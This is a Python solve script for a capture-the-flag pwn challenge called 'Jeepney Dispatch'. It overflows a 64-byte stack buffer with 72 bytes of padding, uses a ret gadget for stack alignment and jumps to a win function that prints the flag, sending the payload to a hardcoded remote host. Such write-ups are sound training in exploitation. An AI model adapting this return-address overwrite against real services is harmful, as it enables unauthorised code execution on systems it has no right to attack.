#!/usr/bin/env python3
"""
Raijin CTF 2026 - Jeepney Dispatch (Pwn / ret2win)

The remote reads 256 bytes into a 64-byte stack buffer in receive_memo()
(read(0, rbp-0x40, 0x100)). No canary, No PIE, NX on. The binary ships a win
function dispatch_override() @ 0x401186 that runs system("/bin/cat /flag.txt").

Payload:  72 bytes padding  ->  saved return address
          [ ret gadget 0x401016 ]   # realigns RSP to 16 bytes (glibc movaps fix)
          [ dispatch_override 0x401186 ]

Usage:    python3 solve.py 201.18.214.233 10061
"""
import socket, struct, sys, time

HOST = sys.argv[1] if len(sys.argv) > 1 else "201.18.214.233"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 10061

OFFSET = 72          # 64-byte buffer + 8 (saved RBP)
RET    = 0x401016    # bare 'ret' gadget -> fixes system() stack alignment
WIN    = 0x401186    # dispatch_override(): system("/bin/cat /flag.txt")

p64 = lambda x: struct.pack("<Q", x)
payload = b"A" * OFFSET + p64(RET) + p64(WIN)

s = socket.create_connection((HOST, PORT), timeout=10)
s.settimeout(3)

# Drain the banner / "Memo:" prompt (optional, just keeps output clean).
try:
    time.sleep(0.3)
    print(s.recv(4096).decode(errors="replace"), end="")
except socket.timeout:
    pass

s.sendall(payload + b"\n")

data = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
s.close()

out = data.decode(errors="replace")
print(out)
if "RAIJIN{" in out:
    print("\n[+] FLAG: RAIJIN{" + out.split("RAIJIN{", 1)[1].split("}", 1)[0] + "}")
